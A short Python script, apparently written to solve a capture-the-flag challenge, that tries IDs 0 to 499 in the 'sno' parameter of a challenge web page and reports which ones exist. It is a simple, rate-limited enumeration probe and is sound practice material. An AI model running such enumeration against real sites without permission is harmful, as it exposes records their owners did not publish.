import requests
import time

base_url = "http://chall.nckuctf.org:28319/announce.html?sno="

# Use a session to reuse TCP connections
with requests.Session() as session:
    for num in range(0, 500):
        try:
            # Add timeout to prevent hanging
            response = session.get(f"{base_url}{num}", timeout=5)
            if response.status_code == 200:
                print(f"Found: {num}")
            
            # Be polite to the server
            time.sleep(0.05)
            
        except requests.RequestException as e:
            print(f"Error checking {num}: {e}")

